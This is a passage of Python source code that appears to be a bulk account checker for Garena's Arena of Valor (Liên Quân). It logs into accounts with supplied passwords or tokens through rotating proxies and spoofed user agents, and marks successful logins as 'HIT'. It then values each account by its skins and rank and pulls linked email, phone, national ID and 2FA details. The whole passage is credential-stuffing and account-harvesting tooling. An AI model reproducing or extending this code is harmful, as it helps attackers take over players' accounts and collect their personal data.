    '10705': 'Zephys Siêu việt', '10801': 'Gildur Tiệc Bãi Biển',
    "13316": "Valhein Mã Hành Vạn Lý", "14120": "Lauriel Mã Đằng Cửu Thế",
    '10912': 'Veera A.I Love you', '10915': 'Veera Thất Sát - Thượng Sinh',
    '11110': 'Violet Vợ người ta', '11113': 'Violet Huyết Ma Thần',
    '11115': 'Violet Thần long tỷ tỷ', '11202': 'Yorn Thế Tử Nguyệt Tộc',
    '11205': 'Yorn Long thần soái', '11212': 'Yorn Vệ Binh ngân hà',
    '11604': 'Butterfly Nữ Quái Nổi Loạn', '11614': 'Butterfly Kim ngư thần nữ',
    '11616': 'Butterfly Thánh nữ khởi nguyên', '11619': 'Butterfly Rockgirl Siêu Đẳng',
    '11808': 'Alice Quân Nhạc Athanor', '12008': 'Mina Linh Xà yêu vũ',
    '12304': 'Maloch Đại Tướng Robot', '12606': 'Arduin Bạch vệ chiến giáp',
    '12608': 'Arduin Ngạo Hổ Hàn Đao', '12801': 'Lữ Bố Tiệc Bãi Biển',
    '12806': 'Lữ Bố Tư lệnh Robot', '12812': 'Lữ Bố Cửu Thiên Lôi Thần',
    '12907': 'Triệu Vân Kỵ sĩ tận thế', '13005': 'Airi Kiemono',
    '13006': 'Airi Bạch Kiemono', '13104': 'Murad Siêu việt',
    '13108': 'Murad Siêu việt 2.0', '13109': 'Murad Chí tôn thần kiếm',
    '13204': 'Hayate Tử thần vũ trụ', '13212': 'Hayate Thống Soái Dạ Ưng',
    '13302': 'Valhein Vũ khí tối thượng', '13313': 'Valhein Đệ nhất thần thám',
    '13609': 'Ilumia Khải Huyền Thiên Hậu', '13612': 'Ilumia Nộ hải Thiên ngư',
    '13705': 'Paine Tử xà Bá tước', '14104': 'Lauriel Thánh quang sứ',
    '14107': 'Lauriel Tinh vân sứ', '14109': 'Lauriel thiên sứ công nghệ',
    '14110': 'Lauriel Phi thiên', '14117': 'Lauriel Vũ khúc miêu ảnh',
    '14118': 'Lauriel Thiên nữ Dạ Ưng', '14206': 'Natalya Nghiệp Hoả Yêu Hậu',
    '14404': 'Taara Tiệc bãi biển', '15007': 'Nakroth Lôi Quang Sứ',
    '15202': 'Điêu Thuyền Tiệc bãi biển', '15204': 'Điêu Thuyền WaVe',
    '15211': 'Điêu Thuyền Thất Tịch Tiên Tử', '15409': 'Yena WaVe',
    '15413': 'Yena Trấn Yêu Thần Lộc', '15611': 'Aleister HLV bất bại',
    '15704': 'Raz Chiến thần Muay Thái', '15705': 'Raz Siêu việt',
    '16607': 'Arthur Siêu Việt', '16703': 'Ngộ Không Siêu việt',
    '16705': 'Ngộ Không Siêu việt 2.0', '16710': 'Ngộ Không Tân niên Võ Thần',
    '16711': 'Ngộ Không Thần Giáp Xích Diễm', '16712': 'Ngộ Không Tề Thiên Võ Thánh',
    '17106': 'Cresht Bách Tướng Lão Tam', '17309': 'Fennik Phong Tranh Thám Xuân',
    '18408': 'Helen Bé Hoa Xuân', '18702': 'Arum Vũ khúc long hổ',
    '18704': 'Arum Vũ khúc thần sứ', '19002': 'Tulen Tân Thần Thiên Hà',
    '19006': 'Tulen Tân thần hoàng kim', '19012': 'Tulen Tân niên vệ thần',
    '19013': 'Tulen Tiêu Dao Vũ Thần', '19509': 'Enzo Sát thần Bạch Hổ',
    '19605': 'Elsu Sứ giả tận thế', '19609': 'Elsu Trấn thiên phi hồ',
    '50111': "Tel'Annas Vũ khúc yêu hồ", '50117': "Tel'Annas Thiên Vũ Thần Long",
    '50604': 'Omen Đao phủ tận thế', '51003': 'Liliana Nguyệt mị ly',
    '51004': 'Liliana Tiểu thơ anh đào', '51005': 'Liliana Tân nguyệt mị ly',
    '51009': 'Liliana WaVe', '51013': 'Liliana Lưu Thủy Thần Long',
    '51208': 'Rourke Bách Tướng Lão Đại', '51306': 'Zata Chí tôn Tà Phượng',
    '51808': 'Quillen Nghịch thiên long đế', '52007': 'Veres Kimono',
    '52404': 'Capheny Kimono', '52709': 'Sephera Bách nhạn ngân linh',
    '53304': 'Laville Xạ Thần Tinh Vệ', '53309': 'Laville Vệ binh giáng sinh',
    '53503': 'Sinestrea Wave', '53703': 'Allain Tuyết sơn song kiếm',
    '54802': 'Bijan Hoàng kim cơ giáp', '56703': 'Erin Tình yêu cổ tích',
    '59901': 'Billow Thiên Tướng - Độ Ách',
    '10603': 'Krixi Tiệc Bãi Biển', '51504': 'Richter Kiếm thần Susanoo',
    # --- new ---
    '10714': 'Zephys Kỷ Nguyên Hổ Phách',
    '10916': "Veera My Melody's Love", '11105': 'Violet Tiệc bãi biển',
    '14213': 'Natalya Nguyệt Ảnh Kiếm Tiên', '14214': "Natalya Kuromi's Heart",
    '15216': 'Điêu Thuyền Tuế Hàn Đỗ Quyên', '16304': 'Ryoma Samurai huyền thoại',
    '16311': 'Ryoma Maple Frost', '17408': 'Stuart Siêu Trùm phản diện',
    '19109': 'Rouie Lữ hành Thời không', '20601': 'Charlotte Hexsword',
    '52108': 'Florentino Bá vương Âm nhạc', '52113': 'Florentino Kỷ Nguyên Hổ Phách',
    '52710': 'Sephera Nova Stardust', '53701': 'Allain Hắc kiếm sĩ Kirito',
    '54507': 'Yue Hỗn Độn Thần Ma', '54805': 'Bijan Lữ Hành Thời Không',
    '56704': 'Erin Huyễn Ảnh Mị Điệp', '59802': 'Bolt Baron Thiên Phủ',
    # --- new ---
    '50120': "Tel'annas Kỷ Nguyên Hổ Phách", '59902': 'Billow T-Rex Bất Bại',
    '15903': 'Dolia Nhật Ký Tình Yêu', '15905': 'Dolia Mã Khởi Thiên Ca',
    '51814': 'Quillen Thẩm phán Trăng khuyết', '52908': 'Volkath Ma Ảnh Thần Đao',
    '56301': 'Heino Nhật Ký Tình Yêu', '50121': "Tel'annas Tiệc bãi biển",
    '19016': 'Tulen Thiên Cơ Bạch Trạch',
    '53612': 'Aoi Mikasa', '53611': 'Aoi Bách thú triều Long',
    '53513': 'Sinestrea Định Vị Tuyệt Đối', '54607': 'Teeri Vân Y Cẩm Tú',
    '54806': 'Bijan Giai điệu Giáng Sinh', '11215': 'Yorn Conan Edogawa',
    '16612': 'Arthur Pompompurin Oath', '12913': 'Triệu Vân Chiến Thần Vô Song',
    '53311': 'Laville Thợ Săn Truy Ảnh', '52014': 'Veres Idol Giáng Sinh',
    # --- from all-heroes-skins.json (SS / SS+ / SS Hữu hạn) ---
    '50613': 'Omen Liệt Hỏa Thiên Cang',
    '51802': 'Quillen Đặc công mãng xà',
    '11610': 'Butterfly Asuna Tia chớp',
    '53702': 'Allain Kirito',
}

SKIN_SSS = {
    '10620': 'Krixi Phù thủy thời không', '11107': 'Violet Thứ nguyên vệ thần',
    '11119': 'Violet Vọng nguyệt Long Cơ', '11607': 'Butterfly Phượng Cửu Thiên',
    '12912': 'Triệu Vân Minh Chung Long Đế', '13011': 'Airi Bích hải thánh nữ',
    '13015': 'Airi Thứ nguyên Vệ thần',
    '13116': 'Murad Tuyệt thế thần binh', '13118': 'Murad Thánh Luân Kiếm Thánh',
    '13210': 'Hayate Tu Di Thánh Đế', '14111': 'Lauriel Thứ nguyên vệ thần',
    '15009': 'Nakroth thứ nguyên vệ thần', '15013': 'Nakroth Quỷ thương liệp đế',
    '15015': 'Nakroth Bạch diện chiến thương', '15412': 'Yena Huyền cửu thiên',
    '15710': 'Raz Bão vũ Cuồng lôi', '19007': 'Tulen Chí tôn kiếm tiên',
    '19009': 'Tulen Thần sứ ST.L-79', '50105': "Tel'Annas Thần sứ F.E.E-X1",
    '50108': "Tel'Annas Thứ nguyên vệ thần", '50112': "Tel'Annas Tân niên vệ thần",
    '50119': "Tel'Annas Lân Quang Thánh Diệu", '52011': 'Veres Lưu ly Long mẫu',
    '52414': 'Capheny Càn Nguyên Điện Chủ', '54307': 'Aya Công chúa cầu vồng',
    '54804': 'Bijan Kình thiên Long Kỵ',
    # --- new (59702 moved to ANIME) ---
    '13314': 'Valhein Thứ nguyên vệ thần', '13613': 'Ilumia Lưỡng Nghi Long Hậu',
    "19908": "Eland'orr Mộng Giới Thần Chủ", '51015': 'Liliana Ma Pháp Tối Thượng',
    # --- from all-heroes-skins.json (SSS / SSS+ / SSS Hữu hạn) ---
    '15217': 'Điêu Thuyền Nhật Nguyệt Thánh Linh',
}

SKIN_ANIME = {
    '10611': 'Krixi Anime', '10709': 'Zephys Inosuke Hashibira',
    '10914': 'Veera Phù thủy Hội họa', '11120': 'Violet Nobara Kugisaki',
    '11610': 'Butterfly Asuna Tia chớp', '11611': 'Butterfly Stacia',
    '11810': 'Alice Phi hành gia', '11812': 'Alice - Eternal Sailor Chibi Moon',
    '12808': 'Lữ Bố Ichigo Kurosaki', '13111': 'Murad Byakuya Kuchiki',
    '13112': 'Murad Zenitsu Agatsuma', '13706': 'Paine Megumi Fushiguro',
    '15012': 'Nakroth Killua', '15212': 'Eternal Sailor Moon',
    '15304': 'Kaine Chiến Binh Kim Quang', '15707': 'Raz Saitama Cosplay',
    '15711': 'Raz Gon', '16307': 'Ryoma Ultraman',
    '16310': 'Ryoma Ailing Samurai', '16311': 'Ryoma Maple Frost',
    '16707': 'Ngộ Không Nhóc tỳ bá đạo', '16909': 'Slimz Siêu Cấp Tối Thượng',
    '17405': 'Stuart Đạo tặc tử quang', '17706': 'Lindis Đồng phục Shihakusho',
    '19015': 'Tulen Satoru Gojo', '19508': 'Enzo Kurapika',
    '19906': "Eland'orr-Tuxedo", '50118': "Tel'Annas Jujutsu Sorcerer",
    '51305': 'Zata Tác gia đương đại', '51907': 'Annette Nữ sinh trung học',
    '52105': 'Florentino SEVEN', '52110': 'Florentino Hisoka',
    '52204': 'Errol Genos', '52710': 'Sephera NoVa Stardust',
    '53107': 'Keera Nezuko Kamado', '53701': 'Allain Kirito Hắc kiếm sĩ',
    '53702': 'Allain Kirito', '54002': 'Bright Toshiro Hitsugaya',
    '54402': 'Yan Tanjiro Kamado',
    # --- new ---
    '13213': 'Hayate Siêu đạo chích Kid', '18906': 'Krizzix Cursed Corpse',
    '19506': 'Enzo Sát quỷ đoàn', '52008': 'Veres Phù thủy trang điểm',
    '52407': 'Capheny Harley Quinn', '52415': 'Capheny Bugcag Assemble',
    '52809': 'Qi Milim Nava', '53308': 'Laville Chiến thần MOBA',
    '53806': 'Iggy Rimuru Tempest', '54309': "Aya Cinnamoroll's Dream",
    '59702': 'Biron Yuji Itadori',
    # --- new ---
    '52810': 'Qi Annie Leonhart', '53612': 'Aoi Mikasa',
    '17108': 'Cresht Eren Jaegar', '15016': 'Nakroth Levi',
    '14412': 'Taara Shion', '11215': 'Yorn Conan Edogawa',
    '10916': "Veera My Melody's Love", '14214': "Natalya Kuromi's Heart",
    '16612': "Arthur Pompompurin's Oath",
}

SKIN_OTHER = {
    '10605': 'Krixi Đêm Noel', '10804': 'Gildur Phán Quan',
    '11103': 'Violet Đặc Vụ Tinh Nhuệ', '11111': 'Violet Điệp Vụ Thần Tốc',
    '11606': 'Butterfly Tuyết Nhung Xà', '12802': 'Lữ Bố Cận chiến Robot',
    '12906': 'Triệu Vân Thần tài', '13104': 'Murad Siêu việt',
    '13302': 'Valhein Vũ khí tối thượng', '13314': 'Valhein Xạ thần Kagutsuchi',
    '15003': 'Nakroth Siêu việt', '16703': 'Ngộ Không Siêu việt',
    '16705': 'Ngộ Không Siêu việt 2.0', '16607': 'Arthur Siêu Việt',
    '15705': 'Raz Siêu việt', '15704': 'Raz Chiến thần Muay Thái',
    '19002': 'Tulen Tân Thần Thiên Hà', '19006': 'Tulen Tân thần hoàng kim',
    '10705': 'Zephys Siêu việt',
}

def _skin_hero_id(skin_id) -> str:
    """Derive AOV hero id from skin item id (hero*100 + skin_index pattern)."""
    sid = str(skin_id).strip()
    if not sid.isdigit():
        return sid
    n = int(sid)
    # Skin IDs are typically hero_id * 100 + variant (e.g. 50111 -> hero 501, 11610 -> 116)
    if n >= 100:
        return str(n // 100)
    return sid


def _classify_skins(owned_ids: list) -> dict:
    """Classify owned skin IDs into SS/SSS/ANIME/OTHER tiers and count unique champions.
    Priority when ID appears in multiple maps: SSS > ANIME > SS > OTHER (1 tier only).
    """
    ss_list, sss_list, anime_list, other_list = [], [], [], []
    hero_ids = set()
    for item_id in owned_ids:
        sid = str(item_id)
        # One skin -> one tier only (priority: SSS > ANIME > SS > OTHER)
        if sid in SKIN_SSS:
            sss_list.append(SKIN_SSS[sid])
        elif sid in SKIN_ANIME:
            anime_list.append(SKIN_ANIME[sid])
        elif sid in SKIN_SS:
            ss_list.append(SKIN_SS[sid])
        elif sid in SKIN_OTHER:
            other_list.append(SKIN_OTHER[sid])
        hero_ids.add(_skin_hero_id(sid))
    return {
        'total_skins': len(owned_ids),
        'total_champs': len(hero_ids),
        'ss': len(ss_list), 'ss_list': ss_list,
        'sss': len(sss_list), 'sss_list': sss_list,
        'anime': len(anime_list), 'anime_list': anime_list,
        'other': len(other_list), 'other_list': other_list,
    }

def _get_app_redirect_url(sock, session_key: bytes, redirect_uri: str) -> str:
    """Use CMD_APP_OAUTH_LOGIN with redirect_uri to obtain a ?code=... login URL."""
    try:
        body = (
            _pf_varint(1, LIEN_QUAN_APP_ID) +
            _pf_str(2, redirect_uri) +
            _pf_varint(3, 1) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return ''
        fields = _proto_decode(resp)
        url = _proto_get(fields, 2, b'')
        return url.decode('utf-8') if isinstance(url, bytes) else str(url)
    except Exception:
        return ''


def _fetch_sale_skins(redirect_url: str, proxy=None) -> dict:
    """Use pre-computed ?code=... redirect URL to authenticate with sale.lienquan.garena.vn."""
    if not HAS_REQUESTS or not redirect_url:
        return {}

    def _once() -> dict:
        sess = _get_http_session(proxy)
        if sess is None:
            return {}
        ua = _random_android_browser_ua()
        headers = {
            "User-Agent": ua,
            "Accept": "application/json, text/plain, */*",
            "Referer": "https://sale.lienquan.garena.vn/",
            "Origin": "https://sale.lienquan.garena.vn",
        }
        # 1) Auth callback — MUST follow redirects để set cookie session sale site
        try:
            sess.get(
                redirect_url,
                allow_redirects=True,
                verify=False,
                timeout=_SKIN_HTTP_TIMEOUT,
                headers={"User-Agent": ua, "Accept": "text/html,application/xhtml+xml,*/*"},
            )
        except Exception:
            # fallback: no-follow still may set Set-Cookie
            try:
                sess.get(
                    redirect_url,
                    allow_redirects=False,
                    verify=False,
                    timeout=_SKIN_HTTP_TIMEOUT,
                    headers={"User-Agent": ua},
                )
            except Exception:
                return {}

        # Warm homepage if cookie jar still thin
        try:
            if len(sess.cookies) < 1:
                sess.get(
                    "https://sale.lienquan.garena.vn/",
                    allow_redirects=True,
                    verify=False,
                    timeout=8,
                    headers={"User-Agent": ua},
                )
        except Exception:
            pass

        gql = {
            "operationName": "getUser",
            "variables": {},
            "query": (
                "query getUser { getUser { id name icon profile { "
                "ownedItemIdList cp discount shopItems boxItems flippedSlots "
                "userPack { id packId box_count startTime duration tcid claimedSeq } "
                "} } }"
            ),
        }
        result = {}
        try:
            resp = sess.post(
                "https://sale.lienquan.garena.vn/graphql",
                json=gql,
                headers=headers,
                verify=False,
                timeout=_SKIN_HTTP_TIMEOUT,
            )
            if resp.status_code == 200:
                body = resp.json() if resp.content else {}
                user = (body.get("data") or {}).get("getUser") if isinstance(body, dict) else None
                # GraphQL errors sometimes still have partial data
                if not user and isinstance(body, dict):
                    user = ((body.get("data") or {}) if isinstance(body.get("data"), dict) else {}).get("getUser")
                if user:
                    profile = user.get("profile") or {}
                    owned = profile.get("ownedItemIdList") or profile.get("owned_item_id_list") or []
                    if not isinstance(owned, list):
                        owned = list(owned) if owned else []
                    result = _classify_skins(owned)
                    try:
                        result["cp"] = int(profile.get("cp", 0) or 0)
                    except Exception:
                        result["cp"] = 0
                    if profile.get("discount") is not None:
                        result["sale_discount"] = profile.get("discount")
                    if user.get("name"):
                        result["sale_name"] = user.get("name")
                    if user.get("icon"):
                        result["sale_icon"] = user.get("icon")
                    if user.get("id") is not None:
                        result["sale_user_id"] = user.get("id")
                    for k in ("shopItems", "boxItems", "flippedSlots"):
                        if profile.get(k) is not None:
                            result[k] = profile.get(k)
                    packs = profile.get("userPack") or []
                    if packs:
                        result["user_packs"] = packs
                        result["user_pack_count"] = len(packs) if isinstance(packs, list) else 1
                    result["_skins_ok"] = True
        except Exception:
            pass

        if not result:
            return {}

        try:
            gql_hist = {
                "query": (
                    "{ getItemHistory(limit: 20, offset: 0) { id source extra costStr "
                    "createdAt itemList { itemId category } } }"
                )
            }
            rh = sess.post(
                "https://sale.lienquan.garena.vn/graphql",
                json=gql_hist,
                headers=headers,
                verify=False,
                timeout=max(8, _SKIN_HTTP_TIMEOUT - 2),
            )
            if rh.status_code == 200:
                hist = (rh.json().get("data") or {}).get("getItemHistory") or []
                if hist:
                    result["item_history"] = hist
        except Exception:
            pass
        try:
            gql_mail = {"query": "{ getMailbox { MaxMailCount RemainingMailboxVacancies } }"}
            rm = sess.post(
                "https://sale.lienquan.garena.vn/graphql",
                json=gql_mail,
                headers=headers,
                verify=False,
                timeout=6,
            )
            if rm.status_code == 200:
                mb = (rm.json().get("data") or {}).get("getMailbox") or {}
                if isinstance(mb, dict) and mb:
                    result["mailbox"] = mb
        except Exception:
            pass
        return result

    last = {}
    for attempt in range(max(1, int(_SKIN_FETCH_RETRIES) + 1)):
        if attempt:
            try:
                _invalidate_http_session(proxy)
            except Exception:
                pass
            time.sleep(0.3 * attempt)
        last = _once()
        # success: got user profile (kể cả 0 skin)
        if last.get("_skins_ok") or last.get("sale_user_id") is not None or "total_skins" in last:
            return last
    return last or {}


def _get_app_redirect_url_retry(sock, session_key: bytes) -> str:
    """Thử vài redirect_uri sale site — GXX đôi khi reject 1 URI."""
    uris = (
        "https://sale.lienquan.garena.vn/login/callback",
        "https://sale.lienquan.garena.vn/",
        "https://sale.lienquan.garena.vn/login/callback/",
    )
    for uri in uris:
        url = _get_app_redirect_url(sock, session_key, uri)
        if url and ("code=" in url or "sale.lienquan" in url or "garena" in url):
            return url
    return ""

# Bảng map AOV rank_id -> số sao Cao Thủ (populate động từ rank_config)
# Key = rank_id (int), Value = stars (1-50)
_AOV_MASTER_STARS: dict = {}
_AOV_MASTER_STARS_LOCK = __import__('threading').Lock()


def _is_master_rank_name(name: str) -> bool:
    if not name:
        return False
    s = unicodedata.normalize("NFKD", str(name).lower()).encode("ascii", "ignore").decode("ascii")
    s = re.sub(r"[^a-z0-9\s]", " ", s)
    s = re.sub(r"\s+", " ", s).strip()
    return "cao thu" in s or "chien tuong" in s


def _ingest_rank_config_stars(rank_cfg: dict) -> None:
    """Populate _AOV_MASTER_STARS from weeklyreport rank_config when possible."""
    if not isinstance(rank_cfg, dict) or not rank_cfg:
        return
    updates = {}
    for rid_s, entry in rank_cfg.items():
        try:
            rid = int(rid_s)
        except (TypeError, ValueError):
            continue
        if not isinstance(entry, dict):
            continue
        name = entry.get("name") or entry.get("rankName") or ""
        stars = 0
        for field in ("stars", "star", "level", "sub_rank", "tier_level",
                      "rank_level", "sub_level", "division", "star_count"):
            v = entry.get(field)
            if v is None:
                continue
            try:
                n = int(v)
            except (TypeError, ValueError):
                continue
            if 1 <= n <= 50:
                stars = n
                break
        if not stars:
            stars = _extract_master_stars(str(name))
        if stars and _is_master_rank_name(str(name)):
            updates[rid] = stars
    if not updates:
        return
    with _AOV_MASTER_STARS_LOCK:
        _AOV_MASTER_STARS.update(updates)

def _fetch_weekly_profile(access_token: str, proxy=None) -> dict:
    """weeklyreport.moba.garena.vn: player name, rank, rank_id, stars."""
    if not HAS_REQUESTS or not access_token:
        return {}

    def _pick_stars(obj: dict, keys: tuple) -> int:
        if not isinstance(obj, dict):
            return 0
        for f in keys:
            if f not in obj or obj.get(f) is None:
                continue
            try:
                n = int(obj.get(f))
            except (TypeError, ValueError):
                continue
            if 1 <= n <= 99:
                return n
        return 0

    star_keys = (
        'star', 'stars', 'rankStar', 'rank_stars', 'rank_star',
        'starNum', 'star_num', 'starCount', 'star_count',
        'curStar', 'cur_star', 'currentStar', 'current_star',
        'rankStarNum', 'show_star', 'showStar',
    )

    for attempt in range(2):
        try:
            ua = _random_android_browser_ua()
            headers = {'Access-Token': access_token, 'Partition': '1011', 'User-Agent': ua}
            resp = _requests.get(
                "https://weeklyreport.moba.garena.vn/api/profile",
                headers=headers, verify=False, timeout=10,
                proxies=_get_http_proxies(proxy),
            )
            if resp.status_code != 200:
                if attempt == 0:
                    time.sleep(0.25)
                    continue
                return {}
            data = resp.json()
            pi = data.get('player_info', {}) or {}
            rank_cfg = data.get('rank_config', {}) or {}
            _ingest_rank_config_stars(rank_cfg)
            rank_name = ''
            rid = pi.get('rank')
            # một số payload để rank id ở key khác
            if rid is None:
                rid = pi.get('rank_id') or pi.get('rankId') or pi.get('grading')
            rank_entry = {}
            stars = _pick_stars(pi, star_keys)
            if not stars:
                stars = _deep_pick_rank_stars(pi)
            if not stars:
                for nk in ('rankInfo', 'rank_info', 'rank_data', 'ranked', 'battle_info', 'battleInfo'):
                    nested = pi.get(nk)
                    if isinstance(nested, dict):
                        stars = _pick_stars(nested, star_keys) or _deep_pick_rank_stars(nested)
                        if stars:
                            break
            # top-level profile fields
            if not stars:
                stars = _deep_pick_rank_stars(data)
            if rid is not None and str(rid) in rank_cfg:
                rank_entry = rank_cfg[str(rid)] or {}
                rank_name = rank_entry.get('name', '') or rank_entry.get('rankName', '')
                if not stars:
                    stars = _pick_stars(rank_entry, star_keys + (
                        'sub_rank', 'tier_level', 'rank_level', 'sub_level', 'division',
                    ))
            # tên rank từ player_info nếu config miss
            if not rank_name:
                rank_name = _deep_pick_rank_name(pi) or _deep_pick_rank_name(data)
            if not stars and rid is not None:
                try:
                    with _AOV_MASTER_STARS_LOCK:
                        stars = int(_AOV_MASTER_STARS.get(int(rid), 0) or 0)
                except Exception:
                    stars = 0
            if not stars and rank_name:
                stars = _extract_rank_stars(rank_name, 0)
            # format chuẩn: gắn sao vào display nếu chưa có
            rank_display = rank_name or (str(rid) if rid not in (None, "") else "")
            out = {
                'name': pi.get('name', '') or pi.get('player_name', '') or '',
                'rank': rank_display,
                'rank_id': rid,
                'rank_stars': int(stars or 0),
                'rank_entry': rank_entry,
                '_source': 'weeklyreport',
            }
            if pi.get('head_pic'):
                out['head_pic'] = pi.get('head_pic')
            if pi.get('player_uid'):
                out['player_uid'] = pi.get('player_uid')
            tinfo = data.get('time') or {}
            if isinstance(tinfo, dict) and (tinfo.get('start') or tinfo.get('end')):
                out['report_time'] = tinfo
            if data.get('report') is not None:
                out['report'] = data.get('report')
            return out
        except Exception:
            if attempt == 0:
                time.sleep(0.25)
                continue
            return {}
    return {}


def _fetch_aov_user_info(access_token: str, region: str = "VN", proxy=None) -> dict:
    if not HAS_REQUESTS or not access_token:
        return {}
    for attempt in range(2):
        try:
            params = {
                "app_id": str(LIEN_QUAN_APP_ID),
                "region": region or "VN",
                "access_token": access_token,
            }
            resp = _requests.get(
                "https://connect.garena.com/api/v1/game/local-requirement/user-info",
                params=params,
                verify=False,
                timeout=10,
                proxies=_get_http_proxies(proxy),
            )
            if resp.status_code == 200:
                data = resp.json()
                if isinstance(data, dict):
                    return data
        except Exception:
            if attempt == 0:
                time.sleep(0.2)
                continue
    return {}


def _enrich_http_hit(out: dict, http_r: dict, proxy=None) -> dict:
    """
    Enrich CAPTCHA/HTTP HIT path.
    Always pull Email/SĐT/CCCD/2FA via password → session_key → account/init
    (HTTP login alone never hits account center).
    """
    token = http_r.get("access_token") or out.get("aov_token") or ""
    account = out.get("account") or ""
    password = out.get("password") or ""

    if token:
        out["aov_access_token"] = token
        open_id = http_r.get("open_id", "")
        if open_id and not out.get("uid"):
            try:
                out["uid"] = int(open_id)
            except (ValueError, TypeError):
                out["uid"] = open_id

        region = (out.get("region") or "VN") or "VN"
        weekly = _fetch_weekly_profile(token, proxy)
        aov_info = _fetch_aov_user_info(token, region=region, proxy=proxy) or {}

        if weekly:
            if weekly.get("name"):
                out["aov_name"] = _prefer_str_field(out.get("aov_name"), weekly.get("name", ""))
            _apply_rank_to_result(
                out,
                rank_name=weekly.get("rank", "") or "",
                rank_id=weekly.get("rank_id"),
                rank_stars=int(weekly.get("rank_stars") or 0),
                rank_entry=weekly.get("rank_entry") or {},
                source="weekly",
            )
            try:
                disc = extra_dump_and_search("http_weekly", weekly, meta={"acc": account})
                if disc.get("extra_keys"):
                    out.setdefault("_extra_discovered", {}).update(disc["extra_keys"])
                    apply_extra_discovered_fields(out, disc["extra_keys"])
            except Exception:
                pass

        if aov_info:
            out["aov_user_info"] = aov_info
        if isinstance(aov_info, dict):
            prefill = ((aov_info.get("data") or {}).get("prefill_mobile") or "").strip()
            if prefill and _truthy_mask(prefill):
                out["aov_prefill_mobile"] = prefill
                if not _truthy_mask(out.get("masked_phone")):
                    out["masked_phone"] = prefill
                out["mobile_bound"] = True
            reg = (aov_info.get("region") or (aov_info.get("data") or {}).get("region") or "").strip()
            if reg and not out.get("region"):
                out["region"] = reg.upper()
            try:
                disc = extra_dump_and_search("http_aov_info", aov_info, meta={"acc": account})
                if disc.get("extra_keys"):
                    out.setdefault("_extra_discovered", {}).update(disc["extra_keys"])
                    apply_extra_discovered_fields(out, disc["extra_keys"])
            except Exception:
                pass

    # Account Center: seed session_key from HTTP login if present, else password SSO
    sso_key = (out.get("sso_key") or http_r.get("sso_key") or "").strip()
    http_sk = (
        out.get("_http_session_key")
        or http_r.get("session_key")
        or ""
    ).strip()
    acct_sec = {}
    if http_sk:
        try:
            sess = _get_http_session(proxy)
            ua = _random_android_browser_ua()
            acct_sec = _account_init_with_session_key(sess, http_sk, ua)
        except Exception:
            acct_sec = {}
    if not acct_sec:
        acct_sec = _fetch_account_security(
            sso_key, proxy, account=account, password=password,
        )
    _apply_acct_sec(out, acct_sec)
    # non-destructive: only mark OK when payload actually has useful fields
    if acct_sec:
        out["_acct_sec_ok"] = True
    # HTTP path: nếu init fail, password login + init lại
    if not out.get("_acct_sec_ok") and account and password:
        try:
            _invalidate_http_session(proxy)
            acct_sec2 = _fetch_account_security(
                sso_key, proxy, retries=2, account=account, password=password,
                alt_keys=[http_sk] if http_sk else [],
            )
            _apply_acct_sec(out, acct_sec2)
            if acct_sec2:
                out["_acct_sec_ok"] = True
        except Exception:
            pass
    # HTTP path has no TCP account info
    if "_tcp_acct_ok" not in out:
        out["_tcp_acct_ok"] = False
    if _truthy_mask(out.get("masked_phone")) or _truthy_mask(out.get("aov_prefill_mobile")):
        out["mobile_bound"] = True
    if int(out.get("email_v") or 0) > 0:
        out["email_verified"] = True
    out["_info_fetch_incomplete"] = bool(not out.get("_acct_sec_ok"))
    out["_fetch_incomplete"] = bool(out.get("_info_fetch_incomplete"))
    out["_needs_proxy_recheck"] = _needs_info_recheck(out)
    # login HIT sticky — fetch fail never demotes to ERROR
    if out.get("status") != "HIT":
        out["status"] = "HIT"

    cc = (out.get("country_code") or "").strip()
    region_raw = (out.get("region") or "VN").strip().upper()
    acc_raw = (out.get("acc_country") or "").strip()
    _resolved = "UNKNOWN"
    for _raw in (cc, acc_raw, region_raw):
        if not _raw:
            continue
        _n = _normalize_country(_raw)
        if _n and _n != "UNKNOWN":
            _resolved = _n
            break
    out["country"] = _resolved

    if out.get("aov_rank") or out.get("aov_rank_stars"):
        _apply_rank_to_result(
            out,
            rank_name=out.get("aov_rank") or "",
            rank_stars=int(out.get("aov_rank_stars") or 0),
        )

    out["status"] = out.get("status") or "HIT"
    _finalize_hit_meta(out)
    return out


def _deep_pick_rank_stars(obj, depth: int = 0) -> int:
    """
    Quét đệ quy object JSON để lấy số sao rank (1-99).
    Bỏ qua field weekly-delta kiểu get_star/lost_star khi đã có cur star.
    """
    if depth > 5 or obj is None:
        return 0
    prefer_keys = (
        "star", "stars", "rankStar", "rank_stars", "rank_star",
        "starNum", "star_num", "starCount", "star_count",
        "curStar", "cur_star", "currentStar", "current_star",
        "rankStarNum", "show_star", "showStar", "iStar", "uiStar",
        "historyMaxStar", "maxStar", "max_star",
    )
    if isinstance(obj, dict):
        # 1) key ưu tiên
        for k in prefer_keys:
            if k not in obj or obj.get(k) is None:
                continue
            try:
                n = int(obj.get(k))
            except Exception:
                continue
            if 1 <= n <= 99:
                return n
        # 2) nested rank objects
        for nk in (
            "rank", "rankInfo", "rank_info", "rankData", "rank_data",
            "ranked", "tier", "grade", "ladder", "seasonRank", "season_rank",
            "currentRank", "curRank", "battleRank",
        ):
            nested = obj.get(nk)
            if isinstance(nested, (dict, list)):
                n = _deep_pick_rank_stars(nested, depth + 1)
                if n:
                    return n
        # 3) any small int under *star* key
        for k, v in obj.items():
            lk = str(k).lower()
            if "star" in lk and "start" not in lk and "delta" not in lk and "lost" not in lk:
                try:
                    n = int(v)
                    if 1 <= n <= 99:
                        return n
                except Exception:
                    pass
            if isinstance(v, (dict, list)) and depth < 3:
                n = _deep_pick_rank_stars(v, depth + 1)
                if n:
                    return n
    elif isinstance(obj, list):
        for it in obj[:20]:
            n = _deep_pick_rank_stars(it, depth + 1)
            if n:
                return n
    return 0


def _looks_like_rank_label(s: str) -> bool:
    s = str(s or "").strip()
    if not s or s.isdigit() or len(s) > 64:
        return False
    fold = unicodedata.normalize("NFKD", s.lower()).encode("ascii", "ignore").decode("ascii")
    fold = re.sub(r"[^a-z0-9\s]", " ", fold)
    fold = re.sub(r"\s+", " ", fold).strip()
    tokens = (
        "dong", "bac", "vang", "kim", "tinh anh", "cao thu", "chien tuong",
        "chien than", "thach dau", "bronze", "silver", "gold", "platinum",
        "diamond", "master", "conqueror", "commander", "t anh", "b kim", "k cuong",
    )
    if any(t in fold for t in tokens):
